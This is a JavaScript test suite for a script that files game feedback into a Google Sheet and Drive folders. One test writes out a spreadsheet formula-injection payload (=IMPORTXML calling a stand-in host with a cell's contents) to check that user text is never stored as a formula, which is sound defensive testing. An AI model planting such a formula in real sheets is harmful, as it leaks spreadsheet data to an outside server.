// The script of the table, tried with as much of Google as it needs: node --test feedback/test.mjs

import assert from "node:assert/strict";
import { test } from "node:test";

import { google } from "./google.mjs";

const id = (n) => n.toString(16).padStart(32, "0");
const base64 = (text) => Buffer.from(text).toString("base64").replaceAll("+", "-").replaceAll("/", "_");
const sent = (n, more = {}) => ({
  form: "1",
  id: id(n),
  kind: "bug",
  text: "Пропала музыка",
  contact: "@anna",
  version: "0.2.0",
  built: "2026-12-27",
  launcher: "0.1.5",
  system: "Windows 11 (26300)",
  ...more,
});
const ready = () => {
  const world = google();
  world.setUp();
  return world;
};

test("the table is made once", () => {
  const world = ready();
  world.setUp();
  assert.equal(world.sheets.length, 1);
  assert.equal(world.disk.all.length, 1);
  assert.deepEqual(world.sheet().row(1).slice(0, 4), ["№", "Дата", "Статус", "Тип"]);
  assert.equal(world.sheet().rule.at, 3);
  assert.equal(world.sheet().rule.rule[0], "новый");
});

test("a sheet with something in it is left alone", () => {
  const world = google();
  world.sheets[0].getRange(1, 1, 1, 1).setValues([["mine"]]);
  world.setUp();
  assert.deepEqual(world.sheets.map((it) => it.name), ["Лист1", "Отзывы"]);
  assert.equal(world.sheets[0].row(1)[0], "mine");
});

test("feedback is a row, a folder and a letter", () => {
  const world = ready();
  const answer = world.post(sent(1, { crash: "ended with an error: 101", log: base64("журнал"), launcher_log: base64("installed"), save: base64("{}") }));
  assert.equal(answer, "taken 1");
  const row = world.sheet().row(2);
  assert.ok(row[1] instanceof Date || row[1].getTime);
  const folder = world.disk.all[1];
  assert.deepEqual(
    [row[0], ...row.slice(2)],
    [1, "новый", "ошибка", "Пропала музыка", "@anna", "0.2.0, сборка 27.12.2026", "0.1.5", "Windows 11 (26300)", "ended with an error: 101", folder.getUrl(), ""],
  );
  assert.equal(folder.name, "0001");
  assert.deepEqual(folder.files.map((it) => [it.name, it.text]), [["game.log", "журнал"], ["launcher.log", "installed"], ["save.json", "{}"]]);
  assert.equal(world.letters.length, 1);
  assert.equal(world.letters[0].to, "owner@example.com");
  assert.match(world.letters[0].body, /Пропала музыка/);
  // a version is not taken for a date
  assert.ok(![...world.sheet().cells.values()].some((it) => it.changed));
  assert.equal(world.locked, 0);
  // it was all written before the next one could begin
  assert.deepEqual(world.log(), []);
});

test("a full sheet grows", () => {
  const world = ready();
  world.sheet().rows = 3;
  for (const n of [1, 2, 3]) assert.equal(world.post(sent(n)), `taken ${n}`);
  assert.equal(world.sheet().rows, 203);
  assert.equal(world.sheet().rule.rows, 202);
});

test("what is too long is refused before it is read", () => {
  const world = ready();
  assert.equal(world.post(sent(1, { log: "A".repeat(6 * 1024 * 1024) })), "wrong");
  assert.equal(world.disk.all.length, 1);
});

test("some of the disk is left to the owner", () => {
  const world = ready();
  world.room = 2 ** 31;
  assert.equal(world.post(sent(1, { log: base64("x") })), "full");
  assert.equal(world.post(sent(1)), "taken 1");
});

test("what breaks off counts for the day", () => {
  const world = ready();
  world.disk.full = true;
  for (let n = 1; n <= 200; n++) assert.equal(world.post(sent(n, { log: base64("x") })), "failed");
  assert.equal(world.post(sent(201)), "full");
});

test("what came twice is one row", () => {
  const world = ready();
  assert.equal(world.post(sent(1)), "taken 1");
  assert.equal(world.post(sent(2)), "taken 2");
  assert.equal(world.post(sent(1)), "taken 1");
  assert.equal(world.sheet().getLastRow(), 3);
  assert.equal(world.letters.length, 2);
});

test("without files there is no folder", () => {
  const world = ready();
  world.post(sent(1));
  assert.equal(world.disk.all.length, 1);
  assert.equal(world.sheet().row(2)[10], "");
});

test("the words of a stranger are never a formula", () => {
  const world = ready();
  const bad = '=IMPORTXML("http://x/"&A1)';
  world.post(sent(1, { text: bad, contact: "+1", version: "=1", launcher: "-1", system: "@x", crash: bad, left_out: "=1" }));
  const cells = [...world.sheet().cells.values()];
  assert.ok(!cells.some((it) => it.formula));
  assert.equal(world.sheet().row(2)[4], ` ${bad}`);
});

test("what is no feedback is refused", () => {
  const world = ready();
  for (const wrong of [{}, sent(1, { text: "  " }), sent(1, { kind: "toString" }), sent(1, { id: "x" }), sent(1, { form: "2" })]) {
    assert.equal(world.post(wrong), "wrong");
  }
  assert.equal(world.sheet().getLastRow(), 1);
});

test("long words are cut and do not break the row", () => {
  const world = ready();
  assert.equal(world.post(sent(1, { text: "я".repeat(120000), contact: "x".repeat(120000) })), "taken 1");
  assert.equal(world.sheet().row(2)[4].length, 40000);
});

test("a day has its end", () => {
  const world = ready();
  world.now = Date.UTC(2026, 11, 27, 12);
  for (let n = 1; n <= 200; n++) assert.equal(world.post(sent(n)), `taken ${n}`);
  assert.equal(world.post(sent(201)), "full");
  // one that is there already is answered all the same
  assert.equal(world.post(sent(7)), "taken 7");
  assert.equal(world.letters.length, 50);
  world.now += 24 * 60 * 60 * 1000;
  assert.equal(world.post(sent(201)), "taken 201");
});

test("what broke off half way leaves nothing and comes again", () => {
  const world = ready();
  const files = { log: base64("x") };
  world.sheet().broken = true;
  assert.equal(world.post(sent(1, files)), "failed");
  world.sheet().broken = false;
  world.disk.full = true;
  assert.equal(world.post(sent(1, files)), "failed");
  world.disk.full = false;
  assert.equal(world.locked, 0);
  assert.equal(world.post(sent(1, files)), "taken 1");
  assert.deepEqual(world.disk.all.slice(1).map((it) => it.trashed), [true, true, false]);
  assert.equal(world.post(sent(2, { log: "not base64!" })), "failed");
});

test("the number goes on after rows were thrown away or sorted", () => {
  const world = ready();
  for (const n of [1, 2, 3]) world.post(sent(n));
  for (const at of [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12]) Object.assign(world.sheet().cell(4, at), { value: "", note: "" });
  assert.equal(world.post(sent(4)), "taken 4");
  assert.equal(world.sheet().row(4)[0], 4);
});

test("without letters the feedback is there all the same", () => {
  const world = ready();
  world.mute = true;
  assert.equal(world.post(sent(1)), "taken 1");
});
